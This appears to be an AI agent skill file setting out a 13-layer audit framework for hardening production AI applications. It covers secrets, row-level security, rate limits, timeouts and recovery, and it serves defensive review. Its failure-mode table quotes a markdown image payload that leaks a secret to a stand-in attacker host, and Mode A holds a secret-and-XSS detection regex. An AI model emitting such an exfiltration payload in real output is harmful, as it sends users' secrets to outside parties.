---
name: ai-production
description: >-
  13-Layer Production AI App Engineering & Audit Framework. Use when building,
  reviewing, hardening, or auditing an AI application from prototype to
  production across all 13 layers (Frontend, APIs, Database, Auth, Hosting,
  Cloud, CI/CD, Security/RLS, Rate Limiting, Caching, Scaling, Observability,
  and Availability/Recovery).
---

# AI Production (13 Layers of a Production AI App)

*From prototype to production, layer by layer.*

## 1. Scope & Routing Boundaries
- **Use for**: Full-stack AI readiness audits (Next.js, FastAPI, Supabase/Postgres, Vercel/Cloud Run, LLM gateways), taking AI prototypes through all 13 infrastructure layers, or systematic study/assessment of production AI controls.
- **Supported Invocations**: `/ai-production`
- **Do NOT use for**: Isolated CSS tweaks, pure GPU inference cluster tuning (`ai-inference-infrastructure`), or deep retrieval/embedding tuning (`ai-rag-retrieval-engineering`).

## 2. Veteran Mental Model: Request-Travel Blast-Radius Audit
AI coding assistants take builders through Layers 1–3 in an afternoon; **real production failures erupt across Layers 4–13**. Audit every AI feature by tracing a single user request end-to-end and asking at each boundary: *"What happens if a malicious user, a retry storm, or an upstream 503 hits this exact hop?"*

- **Secret & Authority Boundary (L1–L4, L8)**: Prompts, model keys, and RAG tenant filters belong strictly server-side behind verified JWTs and PostgreSQL Row-Level Security (RLS).
- **Cost & Time Boundary (L2, L9–L11)**: Validate payload size *before* calling a tokenizer or LLM, enforce per-tenant token/USD caps, attach `AbortController`/request timeouts, and cache deterministic embeddings/responses.
- **Telemetry & Recovery Boundary (L12–L13)**: Pin model snapshot IDs, emit OpenTelemetry `gen_ai.*` traces, maintain a provider fallback + feature-flag kill switch, and test database restore drills.

## 3. The 13 Layers at a Glance

Load only the specific `./layers/*.md` file needed for the active task to keep context sharp:

| # | Layer | The Critical Production Question | Reference |
| :--- | :--- | :--- | :--- |
| 1 | **Frontend Foundations** | How do we stream safely without XSS or client secrets? | [01-frontend-foundations.md](./layers/01-frontend-foundations.md) |
| 2 | **APIs & Backend Logic** | Are schemas, timeouts, and secrets enforced server-side? | [02-apis-backend-logic.md](./layers/02-apis-backend-logic.md) |
| 3 | **Database & Storage** | How are chats, vectors, and audit logs modeled and indexed? | [03-database-storage.md](./layers/03-database-storage.md) |
| 4 | **Auth & Permissions** | Who is the caller, and what tenants/tools may they invoke? | [04-auth-permissions.md](./layers/04-auth-permissions.md) |
| 5 | **Hosting & Deployment** | How do preview envs, TLS, and zero-downtime deploys work? | [05-hosting-deployment.md](./layers/05-hosting-deployment.md) |
| 6 | **Cloud & Compute** | Do serverless timeouts or cold starts break long LLM calls? | [06-cloud-compute.md](./layers/06-cloud-compute.md) |
| 7 | **CI/CD & Version Control** | Are prompt/model diffs tested by evals before merging? | [07-ci-cd-version-control.md](./layers/07-ci-cd-version-control.md) |
| 8 | **Security & RLS** | Can Tenant A ever read Tenant B's rows or vector chunks? | [08-security-rls.md](./layers/08-security-rls.md) |
| 9 | **Rate Limiting** | What stops a bot or bug from burning $5k overnight? | [09-rate-limiting.md](./layers/09-rate-limiting.md) |
| 10 | **Caching & CDN** | Are repeated embeddings, prompts, and assets cached? | [10-caching-cdn.md](./layers/10-caching-cdn.md) |
| 11 | **Load Balancing & Scaling** | How do queues and workers absorb 10× concurrent bursts? | [11-load-balancing-scaling.md](./layers/11-load-balancing-scaling.md) |
| 12 | **Error Tracking & Logs** | Do we trace `gen_ai.usage.*`, latency, and errors per request? | [12-error-tracking-logs.md](./layers/12-error-tracking-logs.md) |
| 13 | **Availability & Recovery** | Can we fail over providers, kill-switch AI, and restore DBs? | [13-availability-recovery.md](./layers/13-availability-recovery.md) |

## 4. Operating Modes & Pre-Launch Commands

### Mode A: Production Readiness Audit
1. Run an automated hygiene sweep across the codebase before manual review:
   ```powershell
   python -c "import pathlib, re; pat=re.compile(r'NEXT_PUBLIC_.*KEY|VITE_.*KEY|sk-[A-Za-z0-9]{20,}|dangerouslySetInnerHTML'); hits=[f'{p}:{i+1}' for p in pathlib.Path('.').rglob('*') if p.suffix in {'.ts','.tsx','.js','.py','.env'} and 'node_modules' not in p.parts for i,l in enumerate(p.read_text(errors='ignore').splitlines()) if pat.search(l)]; print('\n'.join(hits) or 'No obvious secret/XSS patterns')"
   ```
2. Score Layers 1–13 as `Missing`, `Weak`, or `Solid` in request-travel order, prioritizing L1/L2 secret exposure, L8 missing RLS, L9 missing spend caps, and L13 missing timeouts/fallbacks.
3. Deliver a prioritized remediation ledger grounded in [03-next-steps.md](./references/03-next-steps.md).

### Mode B: Incremental Feature Architecture
Plan Layers 4–13 alongside Layers 1–3 before launch: enforce server-side Zod/Pydantic payload caps (`max_length`), Redis/token-bucket rate limiting, EU AI Act Art. 50 AI-interaction disclosure in UI, and immutable model version pinning.

### Mode C: Study & Mastery Assessment
Walk through the 8-question exam and client scenario inside each `./layers/*.md` file, grade against [02-answer-key.md](./references/02-answer-key.md), and follow the 13-day study cadence in [01-how-to-use.md](./references/01-how-to-use.md) or the complete single-volume curriculum in [00-full-guide.md](./references/00-full-guide.md).

## 5. Failure-Mode Matrix & Release Gates

| Incident Pattern | Real-World Failure | Hard Gate Before Launch |
| :--- | :--- | :--- |
| **Client-Bundle Key Leak** | `NEXT_PUBLIC_OPENAI_KEY` scraped from JS bundle in 10 minutes | `0` LLM/service-role secrets in client build artifacts or `NEXT_PUBLIC_*`/`VITE_*` |
| **Missing RLS on Embeddings** | User A's RAG query returns User B's private PDF chunks | Automated cross-tenant integration test proves Tenant A receives `0` rows from Tenant B |
| **Runaway Retry / Token Bill** | Frontend double-submit + missing rate limit drains monthly quota | Server-side char cap + per-user Redis limiter + hard provider billing alert verified |
| **Unescaped Markdown XSS / Exfil** | Model renders `<script>` or `![leak](https://evil.tld?q=secret)` | Strict CSP + HTML escaping + external image domain allowlist in markdown renderer |
| **Unbounded Hanging Streams** | Upstream LLM stalls; Node/FastAPI workers exhaust file descriptors | Explicit connect/read timeouts + `AbortSignal` cleanup + fallback model tested |

## 6. Antigravity Workflow Hooks (`/grill-me`, `/learn`, `/boost`, `/automatic-choose-skills`)
- **`/grill-me` (Pre-Launch Readiness Gate)**: Ask one question at a time with defaults: (1) *Which database holds multi-tenant user or vector data, and is RLS tested by automated cross-tenant queries?* (2) *What is the hard per-user daily token/dollar cap and upstream LLM timeout?* (3) *What happens gracefully if the primary LLM provider returns 503 for 30 minutes?*
- **`/boost` (Deep Reasoning Escalation)**: Engage `/boost` when untangling multi-layer production bottlenecks (e.g., streaming SSE proxies timing out behind Cloudflare/ALB, distributed rate-limiter race conditions, or zero-downtime pgvector schema migrations).
- **`/learn` (Post-Incident Capture)**: Whenever an audit uncovers a recurring prototype blind spot (e.g., missing `AbortSignal` on Edge Functions or unpinned `*-latest` model aliases), codify the check in CI and distill the lesson for `learning_proposal.md`.
- **`/automatic-choose-skills` Handoffs**:
  - Deep agent tool loops & durable checkpointing -> `ai-agent-architect`
  - RAG hybrid search & pre-filter ACLs -> `ai-rag-retrieval-engineering`
  - CI evals, red-teaming & EU AI Act compliance -> `ai-evaluation-safety`
  - GPU serving cluster & KV-cache tuning -> `ai-inference-infrastructure`
  - Deep OWASP security audit -> `appsec-owasp-audit`
  - Postgres indexing, pooling & RLS tuning -> `database-postgresql-performance-optimization`
  - SLO error budgets, alerting & DR drills -> `site-reliability-sre`
